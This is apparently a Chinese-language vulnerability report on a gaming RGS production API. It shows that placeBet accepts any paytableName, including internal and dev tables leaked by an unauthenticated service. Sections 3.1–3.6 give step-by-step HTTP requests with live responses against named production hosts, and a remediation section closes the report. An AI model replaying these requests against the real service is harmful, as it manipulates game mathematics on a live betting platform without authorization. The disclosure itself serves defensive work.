# RGS placeBet 任意 paytableName 选表（跨游戏 / 跨环境内部表）

## 1. 结论
`POST https://api.production.rgs.rubygames.tech/platforms/<platform>/placeBet` 将请求体中的
`paytableName` 直接交给内部 paytable 服务计算派彩，**不校验该 paytable 是否属于 `gameCode`
对应的游戏，也不校验其环境归属**。dev/test 无认证 paytable 微服务
`paytable.dev.rgs.rubygames.tech/paytableNames` 泄露的 104 个内部/实验表名中，**103 个在生产
环境可直接用于真实下注**并返回 `paytableResult`。

- 漏洞类型：broken access control / business logic（服务端信任边界 `gameCode -> paytableName` 被打破）
- 前提：自建平台玩家会话（普通玩家，无 operator 权限）+ 少量余额
- 影响：任意玩家可在生产任意选择游戏数学，覆盖跨游戏与测试/内部表，破坏游戏完整性与公平性

## 2. 前置条件
1. 一个可自助注册的生产平台玩家账号（实测余额 57,264 SWEEP_TICKETS）。
2. 能拿到 RGS launch JWT（平台登录链，见下）。
3. dev/test paytable 微服务匿名可读的表名清单（104 项，另一条 finding 记录）。

## 3. 复现流程

### 3.1 取内部表名清单（无认证）
```http
GET /paytableNames HTTP/1.1
Host: paytable.<env>.rgs.<vendor>.tech
```
返回 JSON 数组/对象，含 `ACES_HIGH`、`NIGHTS_OF_ROMANCE`、`ARROW_FAIL`、`CFIX_NGIG_BALLS_CREDITS`、
`RESKIN_*`、`NGIG_*`、`JPS_GAME`、`PADDYS_CAULDRON_CHAOS_EASY` 等，共 104 个。

### 3.2 取得生产 RGS 玩家会话
```http
POST /player/session/open HTTP/1.1
Host: api.production.rubyscion.tech
Content-Type: application/json

{"<player auth payload>": "..."}
```
```http
POST /player/games/lootwinner/launchconfig HTTP/1.1
Host: api.production.rubyscion.tech
Authorization: Bearer <scion player session>
Site-Domain: player-portal.production.rubyscion.tech
Content-Type: application/json

{"gameId":"aces-high","currency":"SWEEPS_COINS"}
```
响应 `{"gameUrl":"...#token=<launch JWT>"}`。用该 launch JWT 换 RGS 会话：
```http
POST /platforms/<platform>/login HTTP/2
Host: api.production.rgs.rubygames.tech
Content-Type: application/json

{"token":"<launch JWT>","currency":"SWEEP_TICKETS","gameCode":"aces-high"}
```
响应 200：
```json
{"userId":"...","accounts":[{"currency":"POINTS","balance":8696},
 {"currency":"SWEEP_TICKETS","balance":57264}],
 "sessionToken":"<REDACTED>"}
```

### 3.3 读取全部表的精确 RTP（玩家 Bearer 即可）
```http
GET /platforms/<platform>/paytables/rtp?currency=SWEEP_TICKETS&paytables=ACES_HIGH,NIGHTS_OF_ROMANCE,...
Host: api.production.rgs.rubygames.tech
Authorization: Bearer <sessionToken>
```
```json
{"rtps":[{"paytable":"JPS_GAME","rtp":98.5},
         {"paytable":"ACES_HIGH","rtp":96},
         {"paytable":"PADDYS_CAULDRON_CHAOS_EASY","rtp":94.7},
         {"paytable":"ARROW_FAIL","rtp":0}]}
```
104 表全量可读，最高 98.5%（JPS_GAME），**无 >100% 表**。

### 3.4 跨游戏选表下注（核心）
`gameCode` 用 paddys，`paytableName` 换成别的游戏/测试表：
```http
POST /platforms/<platform>/placeBet HTTP/2
Host: api.production.rgs.rubygames.tech
Authorization: Bearer <sessionToken>
Content-Type: application/json

{"gameCode":"paddys-cauldron-chaos","currency":"SWEEP_TICKETS",
 "betAmount":10,"paytableName":"ACES_HIGH"}
```
响应 200（真实扣款 + 按 ACES_HIGH 数学派彩）：
```json
{"betId":"01a1c240-f996-7088-a133-36aaf4f01f3e",
 "paytableResult":{"amountWon":10},
 "accounts":[{"currency":"SWEEP_TICKETS","balance":57244}]}
```

其他已验证表：
- `NIGHTS_OF_ROMANCE` → 200 `amountWon=10`
- `ARROW_FAIL` → 200 `amountWon=0`（净 -10，说明确实按该表数学结算）
- `CFIX_NGIG_BALLS_CREDITS` → 200
  `paytableResult.credits [{"paytableNames":["CFIX_NGIG_2_5","CFIX_NGIG_3","CFIX_NGIG_4"],"creditValue":10,"currency":"SWEEP_TICKETS"}]`

### 3.5 判据与负对照
| 用例 | 请求 paytableName | 结果 | 说明 |
|---|---|---|---|
| 有效跨游戏表 | ACES_HIGH / NIGHTS_OF_ROMANCE / ARROW_FAIL / CFIX_* | 200 + `paytableResult` | 漏洞成立 |
| 被表级校验拒绝 | NGIG_TALES_BOSS | 400 `{"message":"Cannot bet on this paytable"}` | 唯一被拒（1/104），证明是表级校验而非全局无校验 |
| 非法表名 | ZZZ_NOT_EXIST / RESKIN_TEST | 200 仅 `betId`，无 `paytableResult`，余额不变 | 下游算不出，留 pending —— 不可当作生效 |

104 个表逐一实测：**103 个返回 `paytableResult`**，余额 57264 → 56801（每次 10 SWEEP_TICKETS）。
全量结果落盘 `prod_enum.json`、`rtp_all_SWEEP_TICKETS.json`、`rtp_all_POINTS.json`。

### 3.6 额外字段试探（已证否）
`forceWin` / `seed` / `debug` / `amountWon` 等 30+ 字段全部 400 `should not exist` —— placeBet 的
body 走严格 schema，不能直接注入派彩结果。
`/platforms/<platform>/paytables/paytableNames` 带玩家 Bearer 仍 401 —— 表名清单只能在 dev/test
匿名侧拿，侧信道依赖那条无认证服务。

## 4. 修复建议
- 服务端维护 `gameCode -> 允许的 paytableName` 白名单，拒绝跨游戏、跨环境表名。
- `paytableName` 不应由客户端提交，由服务端按游戏配置生成。
- RTP / 内部表元数据路由加 operator 权限校验；dev/test 表命名空间与生产隔离。
- 对全部内部/测试表做生产可用性审计（重点 `ARROW_FAIL`、`CFIX_*`、`RESKIN_*`）。

## 5. 备注
- RTP 全量 <100%，本轮未证明可直接获利，故不按资金铸造定级，仅按越权操纵对局数学定 high。
- 正文中的 launch JWT / sessionToken 均为真实凭据，已脱敏。
